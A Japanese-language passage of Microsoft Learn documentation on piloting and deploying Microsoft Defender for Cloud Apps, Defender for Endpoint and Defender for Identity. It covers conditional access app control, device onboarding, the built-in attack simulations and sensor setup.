詳細については、「 [クラウド検出ダッシュボードを使用して検出されたアプリを表示する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/discovered-apps)」を参照してください。

#### クラウド アプリを管理する

クラウド アプリを検出し、これらのアプリがorganizationでどのように使用されているかを分析したら、選択したクラウド アプリの管理を開始できます。

[Image: クラウド アプリを管理するためのMicrosoft Defender for Cloud Appsのアーキテクチャを示す図。]

この図では、一部のアプリは使用が承認されています。 承認は、アプリを管理するための簡単な方法です。 詳細については、「 [検出されたアプリの管理](https://learn.microsoft.com/ja-jp/defender-cloud-apps/governance-discovery)」を参照してください。

### 手順 6. 条件付きアクセス アプリ制御を構成する

構成できる最も強力な保護の 1 つは、条件付きアクセス アプリ制御です。 この保護には、Microsoft Entra IDとの統合が必要です。 これにより、承認したクラウド アプリに関連するポリシー (正常なデバイスの要求など) を含む条件付きアクセス ポリシーを適用できます。

多要素認証やその他の条件付きアクセス ポリシーを適用するために、Microsoft Entra テナントに SaaS アプリが既に追加されている場合があります。 Microsoft Defender for Cloud Appsは、Microsoft Entra IDとネイティブに統合されます。 必要なのは、Defender for Cloud Appsで条件付きアクセス アプリ制御を使用するようにMicrosoft Entra IDでポリシーを構成することです。 これにより、これらの管理対象 SaaS アプリのネットワーク トラフィックがプロキシとしてDefender for Cloud Apps経由でルーティングされます。これにより、Defender for Cloud Appsはこのトラフィックを監視し、セッション制御を適用できます。

[Image: 条件付きアクセス アプリ制御のアーキテクチャDefender for Cloud Apps示す図。]

この図について:

- SaaS アプリは、Microsoft Entra テナントと統合されます。 この統合により、Microsoft Entra IDは多要素認証を含む条件付きアクセス ポリシーを適用できます。
- SaaS アプリのトラフィックをDefender for Cloud Appsに転送するポリシーがMicrosoft Entra IDに追加されます。 ポリシーでは、このポリシーを適用する SaaS アプリを指定します。 Microsoft Entra IDはこれらの SaaS アプリに適用される条件付きアクセス ポリシーを適用した後、Microsoft Entra ID Defender for Cloud Appsを介してセッション トラフィックを送信 (プロキシ) します。
- Defender for Cloud Appsは、このトラフィックを監視し、管理者によって構成されたすべてのセッション制御ポリシーを適用します。

Microsoft Entra IDに追加されていないDefender for Cloud Appsを使用して、クラウド アプリを検出して承認した可能性があります。 これらのクラウド アプリを Microsoft Entra テナントと条件付きアクセス 規則のスコープに追加することで、条件付きアクセス アプリ制御を利用できます。

Microsoft Defender for Cloud Appsを使用して SaaS アプリを管理する最初の手順は、これらのアプリを検出してから、Microsoft Entra テナントに追加することです。 検出に関するヘルプが必要な場合は、「 [ネットワーク内の SaaS アプリの検出と管理](https://learn.microsoft.com/ja-jp/defender-cloud-apps/tutorial-shadow-it)」を参照してください。 アプリを検出したら、[これらのアプリを Microsoft Entra テナントに追加します](https://learn.microsoft.com/ja-jp/azure/active-directory/manage-apps/add-application-portal)。

次のタスクを使用して、これらのアプリの管理を開始できます。

1. Microsoft Entra IDで、新しい条件付きアクセス ポリシーを作成し、**条件付きアクセス アプリ制御を使用**するように構成します。この構成は、要求をDefender for Cloud Appsにリダイレクトするのに役立ちます。 1 つのポリシーを作成し、すべての SaaS アプリをこのポリシーに追加できます。
2. 次に、Defender for Cloud Appsでセッション ポリシーを作成します。 適用するコントロールごとに 1 つのポリシーを作成します。 サポートされているアプリやクライアントなど、詳細については、「[Microsoft Defender for Cloud Apps セッション ポリシーを作成する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/proxy-intro-aad)」を参照してください。

サンプル ポリシーについては、「[SaaS アプリの推奨Microsoft Defender for Cloud Appsポリシー」を](https://learn.microsoft.com/ja-jp/security/zero-trust/zero-trust-identity-device-access-policies-mcas-saas)参照してください。 これらのポリシーは、すべての顧客の出発点として推奨される [一連の一般的な ID とデバイス アクセス ポリシー](https://learn.microsoft.com/ja-jp/security/zero-trust/zero-trust-identity-device-access-policies-overview) に基づいて構築されます。

### 手順 7. クラウド アプリにセッション ポリシーを適用する

セッション ポリシーを構成したら、それらをクラウド アプリに適用して、それらのアプリへの制御されたアクセスを提供します。

[Image: Defender for Cloud Appsを使用してセッション制御ポリシーを使用してクラウド アプリにアクセスする方法を示す図。]

この図について:

- organization内のユーザーやデバイスから承認されたクラウド アプリへのアクセスは、セッション ポリシーを特定のアプリに適用できるDefender for Cloud Apps経由でルーティングされます。
- 承認されていない、または明示的に承認されていないクラウド アプリは影響を受けません。

セッション ポリシーを使用すると、クラウド アプリをorganizationで使用する方法にパラメーターを適用できます。 たとえば、organizationが Salesforce を使用している場合は、管理対象デバイスのみが Salesforce でorganizationのデータにアクセスできるようにするセッション ポリシーを構成できます。 より簡単な例として、管理されていないデバイスからのトラフィックを監視するようにポリシーを構成し、より厳しいポリシーを適用する前に、このトラフィックのリスクを分析できます。

詳細については、「[Microsoft Defender for Cloud Apps セッション ポリシーの作成](https://learn.microsoft.com/ja-jp/defender-cloud-apps/session-policy-aad)」を参照してください。

### 手順 8. その他の機能を試す

次のDefender for Cloud Apps記事を使用して、リスクを発見し、環境を保護します。

- [疑わしいユーザー アクティビティを検出する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/tutorial-suspicious-activity)
- [危険性のあるユーザーを調査する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/tutorial-ueba)
- [危険な OAuth アプリを調査する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/investigate-risky-oauth)
- [機密情報の検出と保護](https://learn.microsoft.com/ja-jp/defender-cloud-apps/tutorial-dlp)
- [organization内のすべてのアプリをリアルタイムで保護する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/tutorial-proxy)
- [機密情報のダウンロードをブロックする](https://learn.microsoft.com/ja-jp/defender-cloud-apps/use-case-proxy-block-session-aad)
- [管理者検疫でファイルを保護する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/use-case-admin-quarantine)
- [危険なアクション時にステップアップ認証を要求する](https://learn.microsoft.com/ja-jp/defender-cloud-apps/tutorial-step-up-authentication)

Microsoft Defender for Cloud Appsデータの高度なハンティングの詳細については、この[ビデオ](https://learn-video.azurefd.net/vod/player?id=ffdedc73-6edf-45a9-8c90-566296e8d4ec)を参照してください。

### SIEM 統合

[Defender for Cloud Appsを Defender ポータル](https://learn.microsoft.com/ja-jp/defender-xdr/isoc-overview)で統合されたセキュリティ操作のMicrosoft Sentinelと統合したり、汎用的なセキュリティ情報とイベント管理 (SIEM) サービスと統合して、接続されたアプリからのアラートとアクティビティを一元的に監視できます。 Microsoft Sentinelを使用すると、organization全体のセキュリティ イベントをより包括的に分析し、プレイブックを構築して効果的かつ即時に対応できます。

DefenderポータルはMicrosoft Sentinelとの統合セキュリティ運用をサポートし、Defender for Cloud Appsを含むDefenderからの信号をMicrosoft Sentinelに届けます。

詳細については、以下を参照してください:

- [Microsoft Defender ポータルにMicrosoft Sentinelを接続する](https://learn.microsoft.com/ja-jp/azure/sentinel/microsoft-sentinel-onboard)
- [Microsoft Sentinel との統合](https://learn.microsoft.com/ja-jp/defender-cloud-apps/siem-sentinel)
- [一般的な SIEM 統合](https://learn.microsoft.com/ja-jp/defender-cloud-apps/siem)
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/pilot-deploy-defender-endpoint"} -->
## Microsoft Defender for Endpoint をどのように試験導入して展開すればよいですか? - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-endpoint
- Summary: 運用環境の Microsoft 365 テナントでMicrosoft Defender for Endpointをパイロットして展開する方法。

この記事では、organizationでのMicrosoft Defender for Endpointのパイロットとデプロイのワークフローについて説明します。 これらの推奨を活用して、Microsoft Defender for Endpointを個別のサイバーセキュリティツールとして、またはMicrosoft Defenderのエンドツーエンドソリューションの一部としてオンボーディングできます。

この記事では、運用環境の Microsoft 365 テナントがあり、この環境でMicrosoft Defender for Endpointのパイロットとデプロイを行っていることを前提としています。 この方法では、パイロット中に構成した設定とカスタマイズが、完全なデプロイに対して維持されます。

Defender for Endpoint は、侵害によるビジネス上の損害を防止または軽減することで、ゼロ トラスト アーキテクチャに貢献します。 詳細については、Microsoft ゼロ トラスト導入フレームワークの[侵害によるビジネス上の損害の防止または軽減](https://learn.microsoft.com/ja-jp/security/zero-trust/adopt/prevent-reduce-business-damage-breach)に関する記事を参照してください。

重要

複数のセキュリティ ソリューションを並行して実行する場合は、「 [パフォーマンス、構成、およびサポートに関する考慮事項](https://learn.microsoft.com/ja-jp/defender-endpoint/mde-side-by-side)」を参照してください。

既に、Microsoft Defender for Endpointにオンボードされているデバイスの相互セキュリティ除外を構成している可能性があります。 競合を回避するために相互除外を設定する必要がある場合は、「[既存のソリューションの除外リストにMicrosoft Defender for Endpointを追加する](https://learn.microsoft.com/ja-jp/defender-endpoint/switch-to-mde-phase-2#step-2-add-microsoft-defender-for-endpoint-to-the-exclusion-list-for-your-existing-solution)」を参照してください。

### Microsoft Defender XDRのエンド ツー エンドのデプロイ

これは、インシデントの調査や対応など、Microsoft Defender XDRのコンポーネントをデプロイするのに役立つシリーズの 6 の記事 4 です。

[Image: Microsoft Defender XDR のパイロット導入および展開プロセスにおける Microsoft Defender for Endpoint を示す図。]

このシリーズの記事は、エンドツーエンドデプロイの次のフェーズに対応しています。

| 段階 | リンク |
| --- | --- |
| A. パイロットを開始する | [試験運用を開始](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-overview#start-the-pilot) |
| B. Microsoft Defenderコンポーネントのパイロットおよび展開 | - [Defender for Identity をパイロットして展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-identity) - [Defender for Office 365をパイロットして展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-office-365) - **Defender for Endpoint をパイロットして展開する** (この記事)  - [Microsoft Defender for Cloud Apps を試験導入してデプロイする](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-cloud-apps) |
| C. 脅威の調査と対応 | [インシデントの調査と対応を実践する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-investigate-respond) |

### Defender for Endpoint のワークフローをパイロットしてデプロイする

次の図は、IT 環境に製品またはサービスをデプロイするための一般的なプロセスを示しています。

[Image: パイロット、評価、および完全なデプロイ導入フェーズの図。]

まず、製品またはサービスを評価し、organization内でどのように機能するかを評価します。 次に、テスト、学習、カスタマイズのために、運用環境インフラストラクチャの適切な小さなサブセットを使用して、製品またはサービスをパイロットします。 その後、インフラストラクチャ全体または組織全体を対象とするまで、デプロイの対象範囲を段階的に拡大します。

運用環境で Defender for Endpoint をパイロットして展開するためのワークフローを次に示します。

[Image: Microsoft Defender for Endpointをパイロットしてデプロイする手順を示す図。]

次の手順を実行します。

1. ライセンスの状態を確認する
2. サポートされている管理ツールのいずれかを使用してエンドポイントをオンボードする
3. パイロット グループを確認する
4. 機能を試す

デプロイ ステージごとに推奨される手順を次に示します。

| デプロイ段階 | 説明 |
| --- | --- |
| 評価する | Defender for Endpoint の製品評価を実行します。 |
| パイロット | パイロット グループに対して手順 1 ~ 4 を実行します。 |
| 全面展開 | 手順 3 でパイロット グループを構成するか、パイロットを超えて拡張し、最終的にすべてのデバイスを含むようにグループを追加します。 |

#### ハッカーから組織を保護する

Defender for Identity は、独自の強力な保護を提供します。 しかし、Microsoft Defenderの他の機能と組み合わせることで、Defender for Endpointは共有信号にデータを提供し、攻撃の防止に役立ちます。

サイバー攻撃の例と、Microsoft Defender XDRのコンポーネントが検出と軽減にどのように役立つかを次に示します。

[Image: Microsoft Defender XDR が脅威チェーンをどのように阻止するかを示す図。]

Defender for Endpoint は、組織で管理されているデバイス上で悪用される可能性のある、デバイスやネットワークの脆弱性を検出します。

Microsoft Defenderは、すべてのMicrosoft Defenderコンポーネントからの信号を相関させ、攻撃の全ストーリーを提供します。

### Defender for Endpoint アーキテクチャ

次の図は、Microsoft Defender for Endpoint のアーキテクチャと統合を示しています。

[Image: Microsoft Defender XDR評価環境にMicrosoft Defender for Endpointを追加する手順を示す図。]

この表では、図について説明します。

| コールアウト | 説明 |
| --- | --- |
| 1 | デバイスは、サポートされている管理ツールの 1 つを介してオンボードされます。 |
| 2 | オンボードデバイスは、Microsoft Defender for Endpoint信号データを提供し、応答します。 |
| 3 | マネージド デバイスは、Microsoft Entra IDに参加または登録されます。 |
| 4 | ドメインに参加している Windows デバイスは、Microsoft Entra Connect を使用してMicrosoft Entra IDに同期されます。 |
| 5 | Microsoft Defender for Endpointのアラート、調査、応答はMicrosoft Defenderで管理されます。 |

ヒント

Microsoft Defender for Endpointには、事前構成済みのデバイスを追加し、シミュレーションを実行してプラットフォームの機能を評価できる製品内評価ラボも付属しています。 ラボには、高度なハンティングや脅威分析などの多くの機能のガイダンスなど、Microsoft Defender for Endpointの価値をすばやく示すのに役立つ、簡略化されたセットアップ エクスペリエンスが付属しています。 詳細については、「機能の [評価](https://learn.microsoft.com/ja-jp/defender-endpoint/evaluation-lab)」を参照してください。 この記事で提供されるガイダンスと評価ラボの主な違いは、評価環境で運用デバイスを使用するのに対し、評価ラボでは非運用デバイスを使用することです。

### 手順 1: ライセンスの状態を確認する

まず、ライセンスの状態をチェックして、適切にプロビジョニングされたことを確認する必要があります。 これを行うには、管理センターまたは **Microsoft Azure portal**を使用します。

1. ライセンスを表示するには、**Microsoft Azure portal**に移動し、[[Microsoft Azure portal ライセンス\] セクション](https://portal.azure.com/#blade/Microsoft_AAD_IAM/LicensesMenuBlade/Products)に移動します。

    [Image: Microsoft Defender ポータルの [Azure ライセンス] ページのスクリーンショット。]
2. または、管理センターで[**課金**&gt;サブスクリプション] に移動**します**。

    画面に、プロビジョニングされたすべてのライセンスとその現在の状態が表示 **されます**。

    [Image: Microsoft Azure portalの [課金ライセンス] ページのスクリーンショット。]

### 手順 2: サポートされている管理ツールのいずれかを使用してエンドポイントをオンボードする

ライセンスの状態が正しくプロビジョニングされていることを確認したら、デバイスのサービスへのオンボードを開始できます。

Microsoft Defender for Endpointを評価する目的で、評価を行う Windows デバイスをいくつか選択することをお勧めします。

サポートされている管理ツールのいずれを使用することもできますが、Intune では最適に統合できます。 詳細については、「[Microsoft IntuneでMicrosoft Defender for Endpointを構成する](https://learn.microsoft.com/ja-jp/mem/intune/protect/advanced-threat-protection-configure#enable-microsoft-defender-for-endpoint-in-intune)」を参照してください。

「 [デプロイの計画」](https://learn.microsoft.com/ja-jp/defender-endpoint/deployment-strategy) トピックでは、Defender for Endpoint の展開に必要な一般的な手順について説明します。

このビデオでは、オンボード プロセスの概要と、使用可能なツールと方法について説明します。

#### オンボーディング ツールのオプション

次の表に、オンボードする必要があるエンドポイントに基づく使用可能なツールの一覧を示します。

| エンドポイント | ツール オプション |
| --- | --- |
| **Windows** | - [ローカル スクリプト (最大 10 台のデバイス)](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-endpoints-script) - [グループ ポリシー](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-endpoints-gp) - [Microsoft Intune/モバイル デバイス マネージャー](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-endpoints-mdm) - [Microsoft エンドポイント構成マネージャー](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-endpoints-sccm) - [VDI スクリプト](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-endpoints-vdi) |
| **macOS** | - [ローカル スクリプト](https://learn.microsoft.com/ja-jp/defender-endpoint/mac-install-manually) - [Microsoft Intune](https://learn.microsoft.com/ja-jp/defender-endpoint/mac-install-with-intune) - [JAMF Pro](https://learn.microsoft.com/ja-jp/defender-endpoint/mac-install-with-jamf) - [モバイル デバイス管理](https://learn.microsoft.com/ja-jp/defender-endpoint/mac-install-with-other-mdm) |
| **iOS** | [アプリベース](https://learn.microsoft.com/ja-jp/defender-endpoint/ios-install) |
| **Android** | [Microsoft Intune](https://learn.microsoft.com/ja-jp/intune/intune-service/protect/microsoft-defender-deploy-android) |

Microsoft Defender for Endpointをパイロットする場合は、organization全体をオンボードする前に、いくつかのデバイスをサービスにオンボードすることを選択できます。

その後、攻撃シミュレーションの実行や Defender for Endpoint による悪意のあるアクティビティの表示方法など、使用可能な機能を試して、効率的な対応を行うことができます。

### 手順 3: パイロット グループを確認する

[評価の有効化] セクションで説明されているオンボード手順を完了すると、約 1 時間後に [デバイス インベントリ] リストにデバイスが表示されます。

オンボードされたデバイスが表示されたら、機能の試用に進むことができます。

### 手順 4: 機能を試す

一部のデバイスのオンボードを完了し、サービスに報告していることを確認したので、すぐに利用できる強力な機能を試して製品を理解します。

パイロット中に、複雑な構成手順を実行することなく、いくつかの機能を簡単に試して製品の動作を確認できます。

まず、ダッシュボードをチェックアウトします。

#### デバイス インベントリを表示する

デバイス インベントリは、ネットワーク内のエンドポイント、ネットワーク デバイス、IoT デバイスの一覧を表示する場所です。 ネットワーク内のデバイスのビューが提供されるだけでなく、ドメイン、リスク レベル、OS プラットフォームなどの詳細な情報も提供され、最も危険にさらされているデバイスを簡単に識別できます。

#### Microsoft Defender 脆弱性の管理 ダッシュボードを表示する

Defender 脆弱性の管理は、organizationに最も緊急かつ最も高いリスクをもたらす弱点に焦点を当てるのに役立ちます。 ダッシュボードでは、組織の露出スコア、Microsoft セキュア スコア for Devices、デバイス露出の分布、上位のセキュリティに関する推奨事項、脆弱性の高いソフトウェア上位、修復アクティビティ上位、露出度の高いデバイス データ上位の全体像を把握できます。

#### シミュレーションを実行する

Microsoft Defender for Endpointには、パイロット デバイスで実行できる ["Do It Yourself" 攻撃シナリオ](https://securitycenter.windows.com/tutorials)が付属しています。 各ドキュメントには、OS とアプリケーションの要件と、攻撃シナリオに固有の詳細な手順が含まれています。 これらのスクリプトは安全で文書化されており、使いやすいです。 これらのシナリオでは、Defender for Endpoint の機能が反映され、調査エクスペリエンスについて説明します。

提供されたシミュレーションのいずれかを実行するには、少なくとも [1 つのオンボード デバイスが必要です](https://learn.microsoft.com/ja-jp/defender-endpoint/onboard-configure)。

1. **ヘルプ**&gt;**Simulations & チュートリアル**で、シミュレートする使用可能な攻撃シナリオを選択します。

    - **シナリオ 1: ドキュメントがバックドアをドロップする** - ソーシャル エンジニアリングされたルアー ドキュメントの配信をシミュレートします。 このドキュメントは、攻撃者に制御を与える特別に細工されたバックドアを起動します。
    - **シナリオ 2: ファイルレス攻撃の PowerShell スクリプト - PowerShell** に依存するファイルレス攻撃をシミュレートし、攻撃面の縮小と悪意のあるメモリ アクティビティのデバイス学習検出を示します。
    - **シナリオ 3: 自動インシデント対応** - 自動調査をトリガーします。これにより、侵害アーティファクトを自動的に検索して修復してインシデント対応能力をスケーリングします。
2. 選択したシナリオに付属の対応するチュートリアル ドキュメントをダウンロードして読みます。
3. シミュレーション ファイルをダウンロードするか、ヘルプ&gt;に移動してシミュレーション スクリプトをコピーします。 ファイルまたはスクリプトをテスト デバイスにダウンロードすることもできますが、必須ではありません。
4. チュートリアル ドキュメントの指示に従って、テスト デバイスでシミュレーション ファイルまたはスクリプトを実行します。

注:

シミュレーション ファイルまたはスクリプトは攻撃アクティビティを模倣しますが、実際には問題なく、テスト デバイスに損害を与えたり、侵害したりしません。

### SIEM 統合

Defender for Endpoint をMicrosoft Sentinelまたは汎用セキュリティ情報およびイベント管理 (SIEM) サービスと統合して、接続されたアプリからのアラートとアクティビティを一元的に監視できます。 Microsoft Sentinelを使用すると、organization全体のセキュリティ イベントをより包括的に分析し、プレイブックを構築して効果的かつ即時に対応できます。

[Image: SIEM 統合を使用したMicrosoft Defender for Endpointのアーキテクチャを示す図。]

Microsoft Sentinelには、Defender for Endpoint コネクタが含まれています。 詳細については、[Microsoft Sentinel 用 Microsoft Defender for Endpoint コネクタ](https://learn.microsoft.com/ja-jp/azure/sentinel/data-connectors/microsoft-defender-for-endpoint)を参照してください。

汎用 SIEM システムとの統合の詳細については、「[Microsoft Defender for Endpointで SIEM 統合を有効にする](https://learn.microsoft.com/ja-jp/defender-endpoint/configure-siem)」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/pilot-deploy-defender-identity"} -->
## Microsoft Defender for Identity を試験導入してデプロイするにはどうすればよいですか - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-identity
- Summary: Microsoft Defender XDRの一部としてMicrosoft Defender for Identityをパイロットしてデプロイし、organizationのセキュリティ体制を強化する方法について説明します。

この記事では、organizationでMicrosoft Defender for Identityをパイロットしてデプロイするためのワークフローについて説明します。 これらの推奨を活用して、Microsoft Defender for IdentityをMicrosoft Defenderとのエンドツーエンドソリューションの一部としてオンボーディングしてください。

この記事では、運用環境の Microsoft 365 テナントがあり、この環境でMicrosoft Defender for Identityのパイロットとデプロイを行っていることを前提としています。 この方法により、パイロット導入中に設定した各種設定やカスタマイズは、[本番展開](https://learn.microsoft.com/ja-jp/defender-for-identity/deploy/deploy-defender-identity)でも維持されます。

Defender for Identity は、侵害によるビジネス上の損害を防止または軽減することで、ゼロ トラスト アーキテクチャに貢献します。 詳細については、Microsoft ゼロ トラスト導入フレームワークの[侵害によるビジネス上の損害の防止または軽減](https://learn.microsoft.com/ja-jp/security/zero-trust/adopt/prevent-reduce-business-damage-breach)に関する記事を参照してください。

### Microsoft Defenderのエンドツーエンド展開

これは、インシデントの調査や対応など、Microsoft Defender XDRのコンポーネントをデプロイするのに役立つシリーズの 6 の記事 2 です。

[Image: Microsoft Defender XDR のパイロットおよび展開プロセスにおける Microsoft Defender for Identity を示す図。]

このシリーズの記事は、エンドツーエンドデプロイの次のフェーズに対応しています。

| 段階 | リンク |
| --- | --- |
| A. パイロットを開始する | [試験運用を開始](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-overview#start-the-pilot) |
| B. Microsoft Defender コンポーネントを試験導入して展開する | - **Defender for Identity をパイロットして展開する** (この記事)  - [Defender for Office 365をパイロットして展開する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-office-365) - [Defender for Endpoint の試験導入と展開](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-endpoint) - [Microsoft Defender for Cloud Apps を試験導入してデプロイする](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-defender-cloud-apps) |
| C. 脅威の調査と対応 | [インシデントの調査と対応を実践する](https://learn.microsoft.com/ja-jp/defender-xdr/pilot-deploy-investigate-respond) |

### Defender for Identity のワークフローをパイロットしてデプロイする

次の図は、IT 環境に製品またはサービスをデプロイするための一般的なプロセスを示しています。

[Image: パイロット、評価、および完全なデプロイ導入フェーズの図。]

まず、製品またはサービスを評価し、organization内でどのように機能するかを評価します。 次に、テスト、学習、カスタマイズのために、運用環境インフラストラクチャの適切な小さなサブセットを使用して、製品またはサービスをパイロットします。 その後、インフラストラクチャ全体または組織全体を対象とするまで、デプロイの対象範囲を段階的に拡大します。

運用環境で Defender for Identity をパイロットして展開するためのワークフローを次に示します。

[Image: Microsoft Defender for Identityをパイロットしてデプロイする手順を示す図。]

次の手順を実行します。

1. Defender for Identity インスタンスを設定する
2. センサーのインストールと構成
3. センサーを使用してマシンでイベント ログとプロキシの設定を構成する
4. Defender for Identity が他のコンピューター上のローカル管理者を識別できるようにする
5. 機能を試す

デプロイ ステージごとに推奨される手順を次に示します。

| デプロイ段階 | 説明 |
| --- | --- |
| 評価する | Defender for Identity の製品評価を実行します。 |
| パイロット | 運用環境でセンサーを使用するサーバーの適切なサブセットに対して手順 1 ~ 5 を実行します。 |
| 全面展開 | 残りのサーバーに対して手順 2～4 を実行し、パイロット対象からすべてのサーバーへ展開します。 |

#### ハッカーから組織を保護する

Defender for Identity は、独自の強力な保護を提供します。 しかし、Microsoft Defenderの他の機能と組み合わせることで、Defender for Identityは共有信号にデータを提供し、攻撃の防止に役立ちます。

サイバー攻撃の例と、Microsoft Defender XDRのコンポーネントが検出と軽減にどのように役立つかを次に示します。

[Image: Microsoft Defender XDR が脅威チェーンをどのように阻止するかを示す図。]

Defender for Identity は、Active Directory Domain Services (AD DS) ドメイン コントローラーと、Active Directory フェデレーション サービス (AD FS) (AD FS) と Active Directory Certificate Services (AD CS) を実行しているサーバーからシグナルを収集します。 これらのシグナルを使用してハイブリッド ID 環境を保護します。これには、侵害されたアカウントを使用してオンプレミス環境内のワークステーション間を横方向に移動するハッカーからの保護が含まれます。

Microsoft Defenderは、すべてのMicrosoft Defenderコンポーネントからの信号を相関させ、攻撃の全ストーリーを提供します。

### Defender for Identity アーキテクチャ

Microsoft Defender for IdentityはMicrosoft Defenderと完全に統合されており、オンプレミスの Active Directoryのアイデンティティからの信号を活用して、組織に向けられた高度な脅威をより正確に特定、検出、調査します。

セキュリティ運用 (SecOps) チームがハイブリッド環境全体で最新の ID 脅威検出と対応 (ITDR) ソリューションを提供できるように、Microsoft Defender for Identityをデプロイします。

- プロアクティブな ID セキュリティ体制の評価を使用して侵害を防止する
- リアルタイム分析とデータ インテリジェンスを使用して脅威を検出する
- 明確で実用的なインシデント情報を使用して、疑わしいアクティビティを調査する
- 侵害された ID に対する自動応答を使用して、攻撃に対応します。 詳細については、「[Microsoft Defender for Identityとは](https://learn.microsoft.com/ja-jp/defender-for-identity/what-is)」を参照してください。

Defender for Identity は、Microsoft Entra ID テナントに同期されたオンプレミスの AD DS ユーザー アカウントとユーザー アカウントを保護します。 Microsoft Entraユーザー アカウントのみで構成される環境を保護するには、「[Microsoft Entra ID保護](https://learn.microsoft.com/ja-jp/azure/active-directory/identity-protection/overview-identity-protection)」を参照してください。

次の図は、Defender for Identity のアーキテクチャを示しています。

[Image: Microsoft Defender for Identityのアーキテクチャを示す図。]

この図について:

- AD DS ドメイン コントローラーと AD CS サーバーにインストールされているセンサーは、ログとネットワーク トラフィックを解析し、分析とレポートのためにMicrosoft Defender for Identityに送信します。
- センサーは、サード パーティの ID プロバイダーの AD FS 認証を解析することもできます。また、フェデレーション認証 (図の点線) を使用するようにMicrosoft Entra IDが構成されている場合も解析できます。
- Microsoft Defender for IdentityはMicrosoft Defenderにシグナルを共有します。

Defender for Identity センサーは、次のサーバーに直接インストールできます。

- **AD DS ドメイン コントローラー**。 センサーは、専用サーバーやポート ミラーリングの構成を必要とせずに、ドメイン コントローラーのトラフィックを直接監視します。
- **AD FS サーバー/AD CS サーバー**。 センサーは、ネットワーク トラフィックと認証イベントを直接監視します。

Defender for Identity のアーキテクチャの詳細については、「[Microsoft Defender for Identity アーキテクチャ](https://learn.microsoft.com/ja-jp/defender-for-identity/architecture)」を参照してください。

### 手順 1: Defender for Identity インスタンスを設定する

Defender ポータルにサインインして、サポートされているサービス (Microsoft Defender for Identityなど) のデプロイを開始します。 詳細については[、「Microsoft Defenderを使い始める](https://learn.microsoft.com/ja-jp/defender-for-identity/deploy/deploy-defender-identity##start-using-microsoft-defender-xdr)」をご覧ください。

### 手順 2: センサーをインストールする

Defender for Identity では、オンプレミスの ID とネットワーク コンポーネントが環境に Defender for Identity センサーをインストールするための最小要件を満たしていることを確認するための前提条件となる作業が必要です。

環境の準備ができていることを確認したら、容量を計画し、Defender for Identity への接続を確認します。 準備ができたら、オンプレミス環境のドメイン コントローラー、AD FS、AD CS サーバーで Defender for Identity センサーをダウンロード、インストール、構成します。

| 手順 | 説明 | 詳細情報 |
| --- | --- | --- |
| 1 | 環境が Defender for Identity の前提条件を満たしていることを確認します。 | [Microsoft Defender for Identity の前提条件](https://learn.microsoft.com/ja-jp/defender-for-identity/prerequisites) |
| 2 | 必要なMicrosoft Defender for Identityセンサーの数を決定します。 | [Microsoft Defender for Identity の容量を計画する](https://learn.microsoft.com/ja-jp/defender-for-identity/capacity-planning) |
| 3 | Defender for Identity サービスへの接続を確認する | [ネットワーク アクティビティを確認する](https://learn.microsoft.com/ja-jp/defender-for-identity/deploy/quick-installation-guide#check-network-connectivity) |
| 4 | Defender for Identity センサーをダウンロードしてインストールする | [Defender for Identity のインストール](https://learn.microsoft.com/ja-jp/defender-for-identity/deploy/quick-installation-guide#install-defender-for-identity) |
| 5 | センサーを構成する | [Microsoft Defender for Identity センサーの設定を構成する](https://learn.microsoft.com/ja-jp/defender-for-identity/deploy/configure-sensor-settings) |

### 手順 3: センサーを使用してマシンでイベント ログとプロキシ設定を構成する

センサーをインストールしたマシンで、検出機能を有効にして強化するように Windows イベント ログ収集を構成します。

| 手順 | 説明 | 詳細情報 |
| --- | --- | --- |
| 1 | Windows イベント ログ収集を構成する | [Windows イベント監査を構成する](https://learn.microsoft.com/ja-jp/defender-for-identity/deploy/configure-windows-event-collection) |

### 手順 4: Defender for Identity が他のコンピューター上のローカル管理者を識別できるようにする

横移動パス (LMP) 検出Microsoft Defender for Identityは、特定のマシン上のローカル管理者を識別するクエリに依存します。 これらのクエリは、Defender for Identity Service アカウントを使用して SAM-R プロトコルで実行されます。

Windows クライアントとサーバーで Defender for Identity アカウントが SAM-R を実行できるようにするには、ネットワーク アクセス ポリシーに記載されている構成済みのアカウントに加えて、Defender for Identity サービス アカウントを追加するために、グループ ポリシーを変更する必要があります。 **ドメイン コントローラーを除く**すべてのコンピューターにグループ ポリシーを適用してください。

これを行う方法については、「[sam-R を構成して、Microsoft Defender for Identityで横移動パスの検出を有効にする](https://learn.microsoft.com/ja-jp/defender-for-identity/deploy/remote-calls-sam)」を参照してください。

### 手順 5: 機能を試す

Defender for Identity ドキュメントには、さまざまな攻撃の種類を特定して修復するプロセスについて説明する次の記事が含まれています。

- 不審なユーザー、グループ、デバイスなど、[資産を調査](https://learn.microsoft.com/ja-jp/defender-for-identity/investigate-assets)する
- [Microsoft Defender for Identityを使用した LMP の理解と調査](https://learn.microsoft.com/ja-jp/defender-for-identity/understand-lateral-movement-paths)
- [セキュリティ アラートについて](https://learn.microsoft.com/ja-jp/defender-for-identity/understanding-security-alerts)

詳細については、以下を参照してください:

